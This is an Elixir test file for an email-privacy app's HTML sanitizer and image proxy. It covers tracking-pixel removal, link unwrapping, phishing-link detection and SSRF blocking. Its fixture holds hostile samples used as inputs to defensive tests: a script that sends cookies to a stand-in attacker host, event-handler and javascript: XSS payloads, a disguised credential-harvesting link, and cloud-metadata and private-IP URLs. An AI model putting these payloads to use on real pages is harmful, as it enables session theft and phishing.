defmodule Cennad.PrivacyAndSsrfTest do
  use Cennad.DataCase, async: true

  alias Cennad.Privacy.{ImageProxy, TrackerInspector}

  describe "TrackerInspector XSS, spy-pixel, CSS-beacon, click-wrapper & phishing defense" do
    test "strips spy pixels, CSS beacons, scripts, tracking params, and click wrappers while flagging disguised links" do
      user_id = Ecto.UUID.generate()

      malicious_html = """
      <html>
        <head>
          <meta http-equiv="refresh" content="0;url=https://evil.example">
          <link rel="stylesheet" href="https://trk.klaviyomail.com/css-open?uid=999">
          <style>
            @import url('https://hs-analytics.net/import-beacon.css');
            .hero { background-image: url("https://t.yesware.com/bg-pixel.png"); color: #222; }
          </style>
        </head>
        <body onload="stealCookies()">
          <script>fetch('https://attacker.tld/' + document.cookie)</script>
          <iframe src="https://attacker.tld/frame"></iframe>

          <p>Legitimate content image:</p>
          <img src="https://cdn.newsletter.org/photos/mountain.jpg" width="600" height="400" onclick="evil()">

          <!-- Known vendor spy pixel -->
          <img src="https://mailtrack.io/trace/mail/123456.png" width="1" height="1">

          <!-- Heuristic hidden custom spy pixel -->
          <img src="https://custom-agency.io/open/9f8a7b6c5d4e.gif" style="display:none">

          <!-- Wrapped SES link with UTM params -->
          <a href="https://abc123.r.eu-west-1.awstrack.me/L0/https:%2F%2Fexample.wales%2Fpost%3Fid%3D7%26utm_source%3Dnewsletter%26mc_eid%3Dxyz/1/0102">Read Post</a>

          <!-- Disguised phishing link -->
          <a href="https://credential-harvest.ru/login">https://id.apple.com/sign-in</a>

          <!-- Dangerous javascript: link -->
          <a href="javascript:alert(1)">Tap Me</a>
        </body>
      </html>
      """

      res =
        TrackerInspector.inspect_and_sanitize(malicious_html,
          user_id: user_id,
          sender_domain: "sender.co.uk"
        )

      clean = res.html_sanitized

      # XSS & dangerous elements completely gone
      refute clean =~ "<script"
      refute clean =~ "<iframe"
      refute clean =~ "<link"
      refute clean =~ "http-equiv"
      refute clean =~ "onload"
      refute clean =~ "onclick"
      refute clean =~ "javascript:"
      refute clean =~ "hs-analytics.net"
      refute clean =~ "yesware.com"
      refute clean =~ "mailtrack.io"
      refute clean =~ "custom-agency.io/open"

      # Legitimate image has NO live `src=` (zero automatic network leak), only inert proxy token
      refute clean =~ " src="
      assert clean =~ "data-cennad-remote-url=\"https://cdn.newsletter.org/photos/mountain.jpg\""
      assert clean =~ "data-cennad-proxy-token=\""
      assert res.remote_image_count == 1

      # Wrapped link statically unwrapped and UTM/Mailchimp params stripped while keeping ?id=7
      assert clean =~ "href=\"https://example.wales/post?id=7\""
      refute clean =~ "utm_source"
      refute clean =~ "mc_eid"
      assert res.unwrapped_link_count == 1
      assert res.stripped_param_count == 2

      # Disguised link caught
      assert [%{visible_domain: "id.apple.com", actual_domain: "credential-harvest.ru"}] =
               res.disguised_links

      # Detections recorded for Klaviyo, HubSpot, Yesware, Mailtrack, Custom Spy Pixel, Amazon SES, URL params
      vendors = Enum.map(res.detections, & &1.vendor)
      assert "Mailtrack" in vendors
      assert "Yesware" in vendors
      assert "HubSpot" in vendors
      assert "Klaviyo" in vendors
      assert "Amazon SES" in vendors
      assert "Custom Spy Pixel" in vendors
    end
  end

  describe "ImageProxy SSRF & Cross-Tenant Token Security" do
    test "binds proxy tokens to user_id so User B can never redeem User A's token" do
      alice_id = Ecto.UUID.generate()
      bob_id = Ecto.UUID.generate()

      token = ImageProxy.sign_url(alice_id, "https://cdn.example.com/photo.jpg")

      assert {:ok, "https://cdn.example.com/photo.jpg"} = ImageProxy.verify_token(alice_id, token)
      assert {:error, :invalid_token} = ImageProxy.verify_token(bob_id, token)
    end

    test "blocks non-HTTPS schemes, loopback, RFC1918, cloud metadata IPs, IPv6 private ranges, and SVG scripts" do
      assert {:error, :https_required} =
               ImageProxy.validate_public_url("http://93.184.216.34/pic.png")

      for forbidden_url <- [
            "https://127.0.0.1/secret.png",
            "https://10.0.0.5/internal.png",
            "https://172.16.10.2/internal.png",
            "https://192.168.1.1/router.png",
            "https://169.254.169.254/latest/meta-data/",
            "https://100.64.1.1/cgnat.png",
            "https://[::1]/loopback.png",
            "https://[fe80::1]/linklocal.png",
            "https://[fc00::1]/ula.png"
          ] do
        assert {:error, :private_ip_blocked} = ImageProxy.validate_public_url(forbidden_url)
      end

      # DNS rebinding check: domain resolving to IPv4-mapped loopback ::ffff:127.0.0.1 is blocked
      evil_resolver = fn _host ->
        {:ok, [{93, 184, 216, 34}, {0, 0, 0, 0, 0, 0xFFFF, 0x7F00, 0x0001}]}
      end

      assert {:error, :private_ip_blocked} =
               ImageProxy.validate_public_url("https://rebind.attacker.tld/img.png",
                 resolver: evil_resolver
               )

      # Public IP + valid PNG succeeds, while image/svg+xml is rejected
      public_resolver = fn _host -> {:ok, [{93, 184, 216, 34}]} end
      user_id = Ecto.UUID.generate()
      token = ImageProxy.sign_url(user_id, "https://images.example.org/banner.png")

      assert {:ok, %{content_type: "image/png", body: "PNGDATA"}} =
               ImageProxy.fetch_image(user_id, token,
                 resolver: public_resolver,
                 http_get: fn _url ->
                   {:ok,
                    %{status: 200, headers: %{"content-type" => ["image/png"]}, body: "PNGDATA"}}
                 end
               )

      assert {:error, :unsupported_media_type} =
               ImageProxy.fetch_image(user_id, token,
                 resolver: public_resolver,
                 http_get: fn _url ->
                   {:ok,
                    %{
                      status: 200,
                      headers: %{"content-type" => ["image/svg+xml"]},
                      body: "<svg onload=alert(1)/>"
                    }}
                 end
               )
    end
  end
end
